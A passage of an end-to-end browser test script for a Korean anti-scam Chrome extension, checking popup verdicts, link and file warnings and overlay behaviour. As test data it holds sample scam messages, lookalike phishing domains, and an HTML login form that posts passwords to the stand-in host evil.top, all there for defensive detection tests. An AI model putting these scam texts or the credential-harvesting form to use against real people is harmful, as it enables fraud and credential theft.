  const helpOpen = () => opened.some((u) => u.endsWith('/help.html#trade') && u.startsWith('chrome-extension://'));
  for (let i = 0; i < 20 && !helpOpen(); i++) {
    await sleep(300);
    opened = (await send('Target.getTargets')).result.targetInfos.map((t) => t.url);
  }
  check('결과 창 → 피해 대처 화면', helpOpen(), helpOpen() ? '' : opened.join(' '));

  // 키보드로 쓰는 사람: 결과를 닫으면 누르던 버튼으로 돌아와 Enter로 다시 검사할 수 있음
  const press = async (key, code, text) => {
    for (const type of ['keyDown', 'keyUp'])
      await send('Input.dispatchKeyEvent', { type, key, code: key, windowsVirtualKeyCode: code, ...(text && type === 'keyDown' ? { text } : {}) }, listing);
    await sleep(300);
  };
  await press('Escape', 27);
  const backOn = await evaluate(listing, 'document.activeElement?.id');
  await press('Enter', 13, '\r');
  const recheck = await windowSoon(listing);
  check('거래 검사: 결과를 닫으면 버튼으로 초점이 돌아와 다시 검사할 수 있음', backOn === 'scam-shield-trade' && recheck, `${backOn} ${recheck}`);

  const popup = await open(`chrome-extension://${extId}/popup.html`);
  await light(popup);
  await sleep(1000);
  await evaluate(
    popup,
    `(() => {
      const ta = document.querySelector('textarea');
      const set = Object.getOwnPropertyDescriptor(HTMLTextAreaElement.prototype, 'value').set;
      set.call(ta, ${JSON.stringify(POPUP_TEXT)});
      ta.dispatchEvent(new Event('input', { bubbles: true }));
    })()`,
  );
  await sleep(300);
  const locked = await evaluate(popup, "[...document.querySelectorAll('button')].find(b => b.textContent.includes('사기인지 검사')).click(); Promise.resolve().then(() => document.querySelector('textarea').readOnly)");
  check('팝업: 검사하는 동안 글을 고칠 수 없음', locked === true, `${locked}`);
  let verdict = '';
  for (let i = 0; i < 30 && !verdict; i++) {
    await sleep(500);
    verdict = await evaluate(popup, "document.querySelector('.result h2')?.textContent ?? ''");
  }
  check('팝업 메시지 검사', /사기가 의심|조심하세요/.test(verdict), verdict || '결과 없음');
  if (process.env.E2E_SHOTS) {
    await send('Emulation.setDeviceMetricsOverride', { width: 400, height: 900, deviceScaleFactor: 1, mobile: false }, popup);
    const r = await send('Page.captureScreenshot', { format: 'png', captureBeyondViewport: true }, popup);
    writeFileSync('e2e-popup-result.png', Buffer.from(r.result.data, 'base64'));
    // 어두운 화면 설정에서도 확인함
    await send('Emulation.setEmulatedMedia', { features: [{ name: 'prefers-color-scheme', value: 'dark' }] }, popup);
    await sleep(200);
    const d = await send('Page.captureScreenshot', { format: 'png', captureBeyondViewport: true }, popup);
    writeFileSync('e2e-popup-result-dark.png', Buffer.from(d.result.data, 'base64'));
    await light(popup);
  }

  // 팝업은 바깥을 누르면 닫힘: 다시 열면 결과가 남아 있고, '새로 검사'를 누르면 지워짐
  const again = await open(`chrome-extension://${extId}/popup.html`);
  let kept = '';
  for (let i = 0; i < 20 && !kept; i++) {
    await sleep(300);
    kept = (await evaluate(again, "document.querySelector('.result h2')?.textContent ?? ''")) ?? '';
  }
  await send('Browser.grantPermissions', { permissions: ['clipboardReadWrite', 'clipboardSanitizedWrite'] });
  await send('Page.bringToFront', {}, again);
  await evaluate(again, "[...document.querySelectorAll('button')].find(b => b.textContent === '결과 복사')?.click()");
  await sleep(300);
  const copied = (await evaluate(again, 'navigator.clipboard.readText()')) ?? '';
  if (process.env.E2E_SHOTS) {
    await light(again);
    await send('Emulation.setDeviceMetricsOverride', { width: 380, height: 600, deviceScaleFactor: 1, mobile: false }, again);
    await evaluate(again, "document.querySelector('.foot').scrollIntoView({ block: 'end' })");
    const s = await send('Page.captureScreenshot', { format: 'png' }, again);
    writeFileSync('e2e-popup-kept.png', Buffer.from(s.result.data, 'base64'));
  }
  await evaluate(again, "[...document.querySelectorAll('button')].find(b => b.textContent.trim() === '새로 검사')?.click()");
  await sleep(300);
  const forgotten = await evaluate(again, "chrome.storage.session.get('keptCheck').then((r) => !r.keptCheck)");
  check("팝업: 닫았다 열어도 결과가 남고 '새로 검사'로 지움", kept === verdict && forgotten === true, `${kept}, 지움 ${forgotten}`);
  check('결과 복사: 판정과 할 일만, 검사한 글은 빼고', copied.includes(verdict) && !copied.includes(POPUP_TEXT.slice(0, 12)), copied.split('\n')[0]);

  // 팝업의 '지금 사이트': 시험에서는 팝업도 탭이라, 지금 탭을 물으면 정해 둔 탭을 알려 주게 함
  let rowPopup;
  const siteRow = async (match) => {
    const p = (rowPopup = await open('about:blank'));
    await send('Page.enable', {}, p);
    const source = `const q = chrome.tabs?.query?.bind(chrome.tabs); if (q) chrome.tabs.query = async () => (await q({})).filter((t) => t.id === ${match.id}).map((t) => ({ ...t, url: '${match.url}' }));`;
    await send('Page.addScriptToEvaluateOnNewDocument', { source }, p);
    await send('Page.navigate', { url: `chrome-extension://${extId}/popup.html` }, p);
    let text = '';
    for (let i = 0; i < 20 && !text; i++) {
      await sleep(300);
      // 상태를 알아보는 동안에는 주소가 없음
      text = (await evaluate(p, "document.querySelector('.site:has(.host)')?.innerText ?? ''")) ?? '';
    }
    if (process.env.E2E_SHOTS) {
      await light(p);
      await send('Emulation.setDeviceMetricsOverride', { width: 380, height: 600, deviceScaleFactor: 1, mobile: false }, p);
      const s = await send('Page.captureScreenshot', { format: 'png' }, p);
      writeFileSync(`e2e-popup-site-${match.name}.png`, Buffer.from(s.result.data, 'base64'));
    }
    return text;
  };
  const tabsNow = await evaluate(
    options,
    "chrome.tabs.query({}).then((tabs) => Promise.all(tabs.map(async (t) => ({ id: t.id, mark: await chrome.action.getTitle({ tabId: t.id }), live: await chrome.tabs.sendMessage(t.id, { type: 'ping' }).then((r) => typeof r === 'string', () => false) }))))",
  );
  const cautionTab = tabsNow.find((t) => t.mark.includes('조심하세요'));
  const plainTab = tabsNow.find((t) => !t.live);
  const clearTab = tabsNow.find((t) => t.live && !t.mark.includes('·'));
  const cautionRow = await siteRow({ id: cautionTab?.id, url: 'http://naevr-login.localhost/', name: 'caution' });
  const plainRow = await siteRow({ id: plainTab?.id, url: 'https://example.org/', name: 'plain' });
  const clearRow = await siteRow({ id: clearTab?.id, url: 'https://example.org/', name: 'clear' });
  const officialRow = await siteRow({ id: plainTab?.id, url: 'https://www.naver.com/', name: 'official' });
  check(
    "팝업: 지금 사이트 상태",
    cautionRow.includes('이 사이트를 조심하세요') && plainRow.includes('검사하지 않았습니다') && clearRow.includes('못 찾았습니다') && officialRow.includes('네이버 공식'),
    [cautionRow, plainRow, clearRow, officialRow].map((r) => r.split('\n')[0]).join(' | '),
  );

  // 우클릭 검사: 기다리는 동안 창을 띄우고, 창을 띄울 수 없는 탭의 글은 팝업에서 이어서 검사함
  const member = await open(`http://flower-shop.localhost:${PAGE_PORT}/member/login`);
  await sleep(700);
  const memberId = await evaluate(options, 'chrome.tabs.query({}).then((ts) => Math.max(...ts.map((t) => t.id)))');
  const answered = await evaluate(
    options,
    "chrome.tabs.query({}).then((ts) => Promise.all(ts.map((t) => chrome.tabs.sendMessage(t.id, { type: 'show-busy' }).then((r) => r === true, () => false)))).then((r) => r.filter(Boolean).length + '/' + r.length)",
  );
  check('우클릭 검사: 기다리는 동안 창', await windowSoon(member), `답한 탭 ${answered}`);
  if (process.env.E2E_SHOTS) {
    await light(member);
    const s = await send('Page.captureScreenshot', { format: 'png' }, member);
    writeFileSync('e2e-busy.png', Buffer.from(s.result.data, 'base64'));
  }
  // 링크 우클릭 검사: 메뉴를 누른 것처럼 백그라운드에 알리고, 들어가지 않은 채 결과 창이 뜨는지 봄
  const bgTarget = (await send('Target.getTargets')).result.targetInfos.find((t) => t.type === 'service_worker' && t.url.includes(extId));
  const { result: bgSession } = await send('Target.attachToTarget', { targetId: bgTarget?.targetId, flatten: true });
  const bg = bgSession?.sessionId;
  const checkLink = async (linkUrl, words, shot) => {
    await evaluate(
      bg,
      `chrome.contextMenus.onClicked.dispatch({ menuItemId: 'scam-shield-check-link', linkUrl: ${JSON.stringify(linkUrl)} }, { id: ${memberId} })`,
    );
    let text = '';
    for (let i = 0; i < 30 && !text.includes(words); i++) {
      await sleep(300);
      text = await windowText(member);
    }
    if (process.env.E2E_SHOTS) {
      await light(member);
      await sleep(200);
      const s = await send('Page.captureScreenshot', { format: 'png' }, member);
      writeFileSync(`e2e-link-${shot}.png`, Buffer.from(s.result.data, 'base64'));
    }
    return text.includes(words);
  };
  const stayed = await evaluate(member, 'location.href');
  const linkChecks = [
    await checkLink('https://naver.com.login-check.top/a?x=1#secret', '이 링크를 조심하세요', 'bad'),
    await checkLink('https://bit.ly/3xAbC', '어디로 가는지 알 수 없습니다', 'short'),
    await checkLink('https://www.naver.com/', '네이버 공식 주소입니다', 'official'),
    await checkLink('https://example.org/', '경고할 점을 못 찾았습니다', 'plain'),
  ];
  check('링크 우클릭 검사: 들어가지 않고 결과', linkChecks.every(Boolean) && stayed === (await evaluate(member, 'location.href')), `${linkChecks}`);

  // 사이트 경고 위에서 글을 검사해도, 결과를 닫으면 경고가 돌아옴
  const risky = await open(`http://naevr-login.localhost:${PAGE_PORT}/`);
  for (let i = 0; i < 25 && !(await windowOpen(risky)); i++) await sleep(300);
  await evaluate(options, "chrome.tabs.query({}).then((ts) => chrome.tabs.sendMessage(Math.max(...ts.map((t) => t.id)), { type: 'show-error', message: '시험' }))");
  await sleep(400);
  const replaced = !(await pressInWindow(risky, '이 사이트 믿기'));
  await pressInWindow(risky, ''); // ×
  const back = await windowOpen(risky);
  await pressInWindow(risky, '');
  const gone = !(await windowOpen(risky));
  check('사이트 경고가 검사 결과를 닫은 뒤 돌아옴', replaced && back && gone, `${replaced},${back},${gone}`);
  await evaluate(options, "chrome.storage.session.set({ keptCheck: { at: Date.now(), run: true, text: '엄마 나 폰 고장나서 친구 폰으로 연락해. 급하게 100만 원만 이 계좌로 보내줘' } })");
  const handed = await open(`chrome-extension://${extId}/popup.html`);
  let handedVerdict;
  for (let i = 0; i < 20 && !handedVerdict; i++) {
    await sleep(400);
    handedVerdict = await evaluate(handed, "document.querySelector('.result h2')?.textContent");
  }
  const left = await evaluate(options, "chrome.storage.session.get('keptCheck').then((r) => r.keptCheck?.run === true)");
  check('우클릭 검사: 팝업에서 이어서 검사 (한 번만)', Boolean(handedVerdict) && left === false, handedVerdict);

  // 긴 글: 가운데를 검사하지 않았다고 결과 창에서 알림. 기다리는 사이 탭을 닫으면 결과가 팝업에 남음
  const select = (tabId, text) =>
    evaluate(bg, `chrome.contextMenus.onClicked.dispatch({ menuItemId: 'scam-shield-check-selection', selectionText: ${JSON.stringify(text)} }, { id: ${tabId} })`);
  await select(memberId, '내일 점심에 만나서 이야기하자. '.repeat(500));
  const cutTold = await until(async () => (await windowText(member)).includes('끝부분만 검사했습니다'), Boolean);
  await select(memberId, '내일 점심에 만나자');
  await until(async () => { const now = await windowText(member); return now.includes('못 찾았습니다') && !now.includes('끝부분만'); }, Boolean);
  const cutQuiet = !(await windowText(member)).includes('끝부분만');
  check('우클릭 검사: 긴 글은 가운데를 보지 않았다고 알림', cutTold && cutQuiet, `${cutTold},${cutQuiet}`);
  const leaving = await open(`http://flower-shop.localhost:${PAGE_PORT}/member/login`);
  await sleep(1500);
  const leavingId = await evaluate(options, 'chrome.tabs.query({}).then((ts) => Math.max(...ts.map((t) => t.id)))');
  await evaluate(options, "chrome.storage.session.remove('keptCheck')");
  // 결과를 보내기 직전에 탭이 닫힌 것처럼 만듦
  await evaluate(bg, `(() => { const real = chrome.tabs.sendMessage.bind(chrome.tabs); chrome.tabs.sendMessage = (id, m, ...rest) => { if (id === ${leavingId} && m.type === 'show-text-result') { chrome.tabs.sendMessage = real; return Promise.reject(new Error('닫힌 탭')); } return real(id, m, ...rest); }; })()`);
  const popups = async () => (await send('Target.getTargets')).result.targetInfos.filter((t) => t.url.endsWith('/popup.html')).map((t) => t.targetId);
  const openPopups = await popups();
  await select(leavingId, '엄마 나 폰 고장나서 친구 폰으로 연락해. 급하게 100만 원만 이 계좌로 보내줘');
  const keptResult = await until(() => evaluate(options, "chrome.storage.session.get('keptCheck').then((r) => Boolean(r.keptCheck?.outcome))"), Boolean);
  check('우클릭 검사: 기다리는 사이 페이지가 사라져도 결과가 남음', keptResult, String(keptResult));
  await send('Page.close', {}, leaving);
  await sleep(500);
  for (const targetId of await popups()) if (!openPopups.includes(targetId)) await send('Target.closeTarget', { targetId });
  await evaluate(options, "chrome.storage.session.remove('keptCheck')");

  // 카카오톡에서 복사한 글: 제목에 이름표 대신 내용을 보여 줌. 서버가 끊기면 그동안 하지 말아야 할 일을 알려 줌
  const inPopup = async (text, selector) => {
    await evaluate(options, `chrome.storage.session.set({ keptCheck: { at: Date.now(), run: true, text: ${JSON.stringify(text)} } })`);
    const page = await open(`chrome-extension://${extId}/popup.html`);
    let found;
    for (let i = 0; i < 30 && !found; i++) {
      await sleep(300);
      found = await evaluate(page, `document.querySelector('.result, .alert.error') && document.querySelector('${selector}')?.textContent`);
    }
    return [found ?? '', page];
  };
  const [chatTitle] = await inPopup('[김민수] [오후 3:12] 엄마 나 폰 고장나서\n[김민수] [오후 3:13] 급하게 100만원만\n[김민수] [오후 3:13] 이 계좌로 보내줘', '.asked p');
  check('카카오톡에서 복사한 글: 제목에 이름표를 빼고 보여 줌', chatTitle.startsWith('엄마 나 폰 고장나서 급하게'), chatTitle);
  const swTarget = (await send('Target.getTargets')).result.targetInfos.find((t) => t.type === 'service_worker' && t.url.includes(extId));
  const { result: sw } = await send('Target.attachToTarget', { targetId: swTarget.targetId, flatten: true });
  await evaluate(sw.sessionId, "globalThis.realFetch = fetch; globalThis.fetch = async () => { throw new TypeError('Failed to fetch'); }; 1");
  const [cutOff, cutPage] = await inPopup('급한 일이라 지금 바로 돈을 보내야 한대', '.alert.error');
  await evaluate(sw.sessionId, 'globalThis.fetch = globalThis.realFetch; 1');
  await evaluate(cutPage, "document.querySelector('.btn.primary').click()");
  let retried = '';
  for (let i = 0; i < 30 && !retried; i++) {
    await sleep(300);
    retried = (await evaluate(cutPage, "document.querySelector('.result h2')?.textContent")) ?? '';
  }
  check('오류 뒤에 다시 검사하면 결과가 나옴', Boolean(retried), retried);
  check('서버가 끊기면 결과를 볼 때까지 돈을 보내지 말라고 알림', cutOff.includes('연결하지 못했습니다') && cutOff.includes('돈을 보내거나'), cutOff.replace('\n', ' / '));
  await evaluate(options, "chrome.storage.session.remove('keptCheck')");

  // 팝업에 링크만 붙여넣기: 단축 주소를 '못 찾았습니다'이라고 하지 않고, 실제로 갈 주소를 보여 줌. 다시 열어도 남음
  const pasteLink = async (url, shot) => {
    await evaluate(options, `chrome.storage.session.set({ keptCheck: { at: Date.now(), run: true, text: ${JSON.stringify(url)} } })`);
    let seen = '';
    for (const opened of [0, 1]) {
      const p = await open(`chrome-extension://${extId}/popup.html`);
      let text = '';
      for (let i = 0; i < 30 && !text; i++) {
        await sleep(300);
        text = (await evaluate(p, "document.querySelector('.result')?.innerText ?? ''")) ?? '';
      }
      seen += text;
      if (process.env.E2E_SHOTS && opened === 0) {
        await send('Emulation.setDeviceMetricsOverride', { width: 380, height: 600, deviceScaleFactor: 1, mobile: false }, p);
        await light(p);
        const s = await send('Page.captureScreenshot', { format: 'png' }, p);
        writeFileSync(`e2e-popup-link-${shot}.png`, Buffer.from(s.result.data, 'base64'));
      }
    }
    await evaluate(options, 'chrome.storage.session.clear()');
    return seen;
  };
  const shortLink = await pasteLink('bit.ly/3xAbC', 'short');
  const fakeLink = await pasteLink('https://naver.com.login-check.top/a', 'bad');
  check(
    '팝업에 링크만 붙여넣기: 갈 주소와 판정, 다시 열어도 남음',
    shortLink.split('어디로 가는지 알 수 없습니다').length === 3 && !shortLink.includes('못 찾았습니다') && fakeLink.split('이 링크를 조심하세요').length === 3 && fakeLink.includes('login-check.top'),
    fakeLink.split('\n').slice(0, 5).join(' / '),
  );

  // 글 속 링크: 흉내 낸 주소의 진짜 이름과 까닭을 보여 줌 (팝업, 페이지 위 창)
  const parcel = '[CJ대한통운] 주소 불일치로 배송 보류. 확인 naver.com.login-check.top/a 또는 bit.ly/3x 문의 www.naver.com';
  const linkRows = await pasteLink(parcel, 'intext');
  await evaluate(bg, `chrome.contextMenus.onClicked.dispatch({ menuItemId: 'scam-shield-check-selection', selectionText: ${JSON.stringify(parcel)} }, { id: ${memberId} })`);
  let linkWindow = '';
  for (let i = 0; i < 30 && !linkWindow.includes('글 속 링크'); i++) {
    await sleep(300);
    linkWindow = await windowText(member);
  }
  if (process.env.E2E_SHOTS) {
    await light(member);
    const s = await send('Page.captureScreenshot', { format: 'png' }, member);
    writeFileSync('e2e-link-intext.png', Buffer.from(s.result.data, 'base64'));
  }
  const rows = ['글 속 링크가 가는 곳', '의심 주소', '단축 주소', '공식 주소'];
  check('글 속 링크가 가는 곳', rows.every((r) => linkRows.includes(r) && linkWindow.includes(r)), linkRows.split('글 속 링크가 가는 곳')[1]?.replace(/\s+/g, ' ').slice(0, 140));

  // 긴 글: 사기 내용이 맨 앞에 있고 뒤에 긴 안내문이 붙어도 놓치지 않음
  const footer = '본 메일은 발신 전용이며 회신되지 않습니다. 개인정보 처리방침과 이용 약관은 누리집에서 확인할 수 있습니다. '.repeat(70);
  const longMail = await pasteLink(`엄마 나 폰 고장나서 친구 폰으로 연락해. 급하게 100만 원만 이 계좌로 보내줘\n${footer}`, 'long');
  check('긴 글: 앞에 있는 사기 내용도 찾음', longMail.includes(RULES_ONLY ? '조심하세요' : '사기가 의심됩니다'), longMail.slice(0, 60).replace(/\n/g, ' '));

  // 수법에 맞는 요약과 대처 화면: 글마다 결과를 열고 피해 안내 줄을 눌러 새로 열린 화면을 봄
  const helpTabs = async () => (await send('Target.getTargets')).result.targetInfos.filter((t) => t.url.includes('/help.html#'));
  for (const [text, word, want] of [
    ['서울중앙지검 수사관입니다. 고객님 명의 계좌가 불법자금에 쓰여 안전계좌로 옮기셔야 합니다', '수사기관', 'money'],
    ['아이폰15 미개봉 30만원 급처해요 택배만 되고 계좌이체만 받아요 카톡 주세요', '중고거래', 'trade'],
    ['[Web발신] 국민건강보험 검진 결과 통보서 확인 nhis-check.xyz', '가짜 안내', 'info'],
    ['휴대폰에 악성코드가 있으니 원격 제어 앱 애니데스크를 설치하고 접속 코드를 알려 주세요', '원격 앱', 'app'],
  ]) {
    const before = new Set((await helpTabs()).map((t) => t.targetId));
    await evaluate(options, `chrome.storage.session.set({ keptCheck: { at: Date.now(), run: true, text: ${JSON.stringify(text)} } })`);
    const p = await open(`chrome-extension://${extId}/popup.html`);
    let shown = '';
    for (let i = 0; i < 30 && !shown; i++) {
      await sleep(300);
      shown = (await evaluate(p, "document.querySelector('.result .summary')?.textContent ?? ''")) ?? '';
    }
    await evaluate(p, "[...document.querySelectorAll('.result button')].find((b) => /^이미 .*(보냈|설치했)어요$/.test(b.textContent))?.click()");
    let page = '';
    for (let i = 0; i < 15 && !page; i++) {
      await sleep(200);
      page = (await helpTabs()).find((t) => !before.has(t.targetId))?.url.split('#')[1] ?? '';
    }
    check(`수법에 맞는 안내: ${word} → ${want}`, shown.includes(word) && page === want, `${shown} → ${page}`);
  }
  await evaluate(options, 'chrome.storage.session.clear()');

  // 판단하지 못한 글: 초록색 '못 찾았습니다'이나 0점으로 보여 주지 않음 (팝업, 페이지 위 창, 기록)
  const undecided = await pasteLink('급하게 돈 좀 빌려줄 수 있어?', 'undecided');
  await evaluate(bg, `chrome.contextMenus.onClicked.dispatch({ menuItemId: 'scam-shield-check-selection', selectionText: '급하게 돈 좀 빌려줄 수 있어?' }, { id: ${memberId} })`);
  let undecidedWindow = '';
  for (let i = 0; i < 30 && !undecidedWindow.includes('확인이 필요합니다'); i++) {
    await sleep(300);
    undecidedWindow = await windowText(member);
  }
  const noted = await evaluate(options, "chrome.storage.local.get().then((all) => JSON.stringify(all).includes('\"unchecked\":true'))");
  const calm = /못 찾았습니다|\/100/;
  check(
    "판단하지 못한 글: '확인이 필요합니다'",
    undecided.includes('확인이 필요합니다') && undecidedWindow.includes('확인이 필요합니다') && !calm.test(undecided) && !calm.test(undecidedWindow) && noted,
    `${undecided.split('\n')[0]}, ${undecidedWindow.slice(0, 40)}, ${noted}`,
  );

  // 팝업의 '지금 사이트' 버튼: 꺼짐 → 켜기 → 새로고침 → 검사 끝 → 신고
  const setSettings = (patch) =>
    evaluate(options, `chrome.storage.local.get('settings').then((r) => chrome.storage.local.set({ settings: { ...r.settings, ...${JSON.stringify(patch)} } }))`);
  await setSettings({ autoCheck: false });
  await send('Page.reload', {}, member);
  await sleep(700);
  const act = await open('about:blank');
  await send('Page.enable', {}, act);
  const onlyMember = `const q = chrome.tabs?.query?.bind(chrome.tabs); if (q) chrome.tabs.query = async () => (await q({})).filter((t) => t.id === ${memberId}).map((t) => ({ ...t, url: 'https://flower-shop.example/' }));`;
  await send('Page.addScriptToEvaluateOnNewDocument', { source: onlyMember }, act);
  await evaluate(options, 'chrome.storage.session.clear()');
  await send('Page.navigate', { url: `chrome-extension://${extId}/popup.html` }, act);
  const siteSays = async (words) => {
    let text = '';
    for (let i = 0; i < 25 && !text.includes(words); i++) {
      await sleep(200);
      text = (await evaluate(act, "document.querySelector('.site')?.innerText ?? ''")) ?? '';
    }
    if (process.env.E2E_SHOTS) {
      await light(act);
      await send('Emulation.setDeviceMetricsOverride', { width: 380, height: 600, deviceScaleFactor: 1, mobile: false }, act);
      const s = await send('Page.captureScreenshot', { format: 'png' }, act);
      writeFileSync(`e2e-popup-act-${steps.length}.png`, Buffer.from(s.result.data, 'base64'));
    }
    steps.push(text.includes(words));
  };
  const steps = [];
  const pressSite = (label) =>
    evaluate(act, `[...document.querySelectorAll('.site button')].find((b) => b.textContent === '${label}')?.click()`);
  await siteSays('꺼져 있습니다');
  await pressSite('경고 켜기');
  await siteSays('아직 검사하지 않았습니다'); // 껐을 때 연 페이지를 '문제 없음'으로 보여 주면 안 됨
  await pressSite('새로고침');
  await siteSays('못 찾았습니다');
  await pressSite('사기 사이트 같아요');
  await siteSays('신고');
  check('팝업: 지금 사이트에서 경고 켜기·새로고침·신고', steps.every(Boolean), steps.join(', '));

  // 경고를 닫고 다른 곳에 갔다가 뒤로 가기로 돌아와도 위험 표시가 남고, 팝업에서 이유를 다시 볼 수 있음
  const before = await evaluate(options, 'chrome.tabs.query({}).then((ts) => ts.map((t) => t.id))');
  const visited = await open(`http://naevr-login.localhost:${PAGE_PORT}/`);
  for (let i = 0; i < 25 && !(await windowOpen(visited)); i++) await sleep(300);
  await pressInWindow(visited, ''); // ×
  const visitedId = await evaluate(options, `chrome.tabs.query({}).then((ts) => ts.map((t) => t.id).find((id) => !${JSON.stringify(before)}.includes(id)))`);
  await evaluate(visited, `window.kept = true; location.href = 'http://127.0.0.1:${PAGE_PORT}/capture'`);
  await sleep(1200);
  await evaluate(visited, 'history.back()');
  await sleep(1200);
  let badge = '';
  let looks = 0;
  for (; looks < 20 && badge !== '!'; looks++) {
    if (looks) await sleep(250);
    badge = await evaluate(options, `chrome.action.getBadgeText({ tabId: ${visitedId} })`);
  }
  const cached = await evaluate(visited, 'window.kept === true');
  check('뒤로 가기로 돌아와도 위험 표시', badge === '!', `화면을 그대로 되살림 ${cached}, ${looks}번째에 확인`);
  const backRow = await siteRow({ id: visitedId, url: 'http://naevr-login.localhost/', name: 'back' });
  await evaluate(rowPopup, "window.close = () => {}; [...document.querySelectorAll('.site button')].find((b) => b.textContent === '경고 다시 보기')?.click()");
  const reshown = await windowSoon(visited);
  check('팝업의 경고 다시 보기: 닫은 경고를 다시 띄움', backRow.includes('이 사이트를 조심하세요') && reshown, `${backRow.split('\n')[0]}, ${reshown}`);

  // 앞부분을 진짜처럼 꾸민 주소: 진짜 이름만 강조함
  const longHost = await open(`http://naver.com.login-check.localhost:${PAGE_PORT}/`);
  await light(longHost);
  for (let i = 0; i < 25 && !(await windowOpen(longHost)); i++) await sleep(400);
  await sleep(400);
  const { result: tree } = await send('DOM.getDocument', { depth: -1, pierce: true }, longHost);
  const words = (n) => (n.nodeValue ?? '') + (n.children ?? []).map(words).join('');
  const strong = (n) =>
    n.nodeName === 'B' && n.attributes?.includes('now')
      ? words(n)
      : [...(n.children ?? []), ...(n.shadowRoots ?? [])].reduce((hit, c) => hit ?? strong(c), undefined);
  check('가짜 주소: 사이트의 진짜 이름만 강조', strong(tree.root) === `login-check.localhost:${PAGE_PORT}`, strong(tree.root));
  if (process.env.E2E_SHOTS) {
    await send('Emulation.setDeviceMetricsOverride', { width: 560, height: 560, deviceScaleFactor: 1, mobile: false }, longHost);
    const s = await send('Page.captureScreenshot', { format: 'png' }, longHost);
    writeFileSync('e2e-long-host.png', Buffer.from(s.result.data, 'base64'));
  }

  // 방해하는 페이지에서도 경고창이 맨 위에 보이고 눌려야 함
  for (const [level, url, x, y] of [
    ['주의', `http://naevr-login.localhost:${PAGE_PORT}/hostile`, 1000, 60],
    ['높음', `http://flower-shop.localhost:${PAGE_PORT}/files/naver/hostile`, 640, 400],
  ]) {
    const bad = await open(url);
    await send('Emulation.setDeviceMetricsOverride', { width: 1280, height: 800, deviceScaleFactor: 1, mobile: false }, bad);
    await light(bad);
    for (let i = 0; i < 25 && !(await windowOpen(bad)); i++) await sleep(300);
    await sleep(2600); // 페이지가 경고창을 지우고 다시 덮은 뒤
    const onTop = await evaluate(bad, `document.elementFromPoint(${x}, ${y})?.id ?? ''`);
    if (process.env.E2E_SHOTS) {
      const s = await send('Page.captureScreenshot', { format: 'png' }, bad);
      writeFileSync(`e2e-hostile-${level === '높음' ? 'high' : 'caution'}.png`, Buffer.from(s.result.data, 'base64'));
    }
    for (const type of ['rawKeyDown', 'keyUp']) {
      await send('Input.dispatchKeyEvent', { type, key: 'Escape', code: 'Escape', windowsVirtualKeyCode: 27 }, bad);
    }
    await sleep(900);
    const closed = !(await windowOpen(bad));
    check(`방해하는 페이지: '${level}' 경고가 맨 위에 보이고, 닫으면 다시 뜨지 않음`, onTop === 'scam-shield-root' && closed, `맨 위 ${onTop || '없음'}, 닫힘 ${closed}`);
  }

  // 거래 버튼: 설정에서 끄면 나오지 않음
  await setSettings({ tradeButton: false });
  const quiet = await open(`http://listing.localhost:${PAGE_PORT}/products/2`);
  await sleep(1500);
  const hiddenTrade = await evaluate(quiet, "!document.getElementById('scam-shield-trade')");
  await setSettings({ tradeButton: true });
  check('거래 검사 버튼: 설정에서 끄면 나오지 않음', hiddenTrade === true);

  // 파일 검사: 이름을 꾸민 앱 설치 파일은 위험, 보통 글 파일은 조용함
  const filePage = await open(`chrome-extension://${extId}/file.html`);
  await light(filePage);
  await sleep(800);
  for (let i = 0; i < 60 && !(await evaluate(filePage, "!!document.querySelector('input[type=file]')")); i++) await sleep(250);
  const checkFile = async (name, data) => {
    const path = join(profile, name);
    writeFileSync(path, data);
    const { result: doc } = await send('DOM.getDocument', {}, filePage);
    const { result: input } = await send('DOM.querySelector', { nodeId: doc.root.nodeId, selector: 'input[type=file]' }, filePage);
    await send('DOM.setFileInputFiles', { files: [path], nodeId: input.nodeId }, filePage);
    for (let i = 0; i < 40; i++) {
      await sleep(250);
      const done = await evaluate(
        filePage,
        `document.querySelector('.picked .name')?.textContent === ${JSON.stringify(name)} && (document.querySelector('.result h2, .error')?.textContent ?? '')`,
      );
      if (done) return done;
    }
    return '결과 없음';
  };
  const apkVerdict = await checkFile('청첩장.pdf.apk', zip('AndroidManifest.xml', Buffer.from('broken')));
  check('파일 검사: 문서로 꾸민 앱 설치 파일', apkVerdict.includes('위험한 파일'), apkVerdict);
  if (process.env.E2E_SHOTS) {
    await send('Emulation.setDeviceMetricsOverride', { width: 1000, height: 900, deviceScaleFactor: 1, mobile: false }, filePage);
    const fs = await send('Page.captureScreenshot', { format: 'png', captureBeyondViewport: true }, filePage);
    writeFileSync('e2e-file.png', Buffer.from(fs.result.data, 'base64'));
  }
  const txtVerdict = await checkFile('회의록.txt', Buffer.from('회의록'));
  check('파일 검사: 보통 파일은 조용함', txtVerdict.includes('못 찾았습니다'), txtVerdict);

  const unread = await evaluate(filePage, "document.querySelector('.result').textContent.includes('파일 속 글은 읽지 않았습니다')");
  check('파일 검사: 속 내용은 읽지 않았음을 알림', unread === true);
  const webVerdict = await checkFile('청구서.html', Buffer.from('<form action="https://evil.top"><input type="password"></form>'));
  check('파일 검사: 파일로 온 로그인 화면', webVerdict.includes('조심'), webVerdict);
  const heic = await checkFile('IMG_0412.HEIC', Buffer.concat([Buffer.from([0, 0, 0, 24]), Buffer.from('ftypheic'), Buffer.alloc(400)]));
  const nothing = await checkFile('빈사진.jpg', Buffer.alloc(0));
  const noBroken = await evaluate(filePage, "!document.querySelector('.preview')");
  check('열지 못하는 사진: 까닭을 알리고 깨진 그림을 남기지 않음', heic.includes('HEIC') && nothing.includes('빈 파일') && noBroken, `${heic} / ${nothing}`);

  const seenFiles = new Set((await send('Target.getTargets')).result.targetInfos.map((t) => t.targetId));
  // 사진 검사: 글자와 QR을 확장 안에서 읽고, 버튼을 눌러야 검사함
  // IP 주소로 열면 우리 경고창이 사진에 함께 찍힐 수 있음
  const chat = await open(`http://flower-shop.localhost:${PAGE_PORT}/capture`);
  await send('Emulation.setDeviceMetricsOverride', { width: 420, height: 420, deviceScaleFactor: 2, mobile: false }, chat);
  await sleep(800);
  const captured = await send('Page.captureScreenshot', { format: 'png' }, chat);
  const capturePath = join(profile, '캡처.png');
  writeFileSync(capturePath, Buffer.from(captured.result.data, 'base64'));
  const { result: doc2 } = await send('DOM.getDocument', {}, filePage);
  const { result: input2 } = await send('DOM.querySelector', { nodeId: doc2.root.nodeId, selector: 'input[type=file]' }, filePage);
  await send('DOM.setFileInputFiles', { files: [capturePath], nodeId: input2.nodeId }, filePage);
  let readText = '';
  for (let i = 0; i < 120 && !readText; i++) {
    await sleep(500);
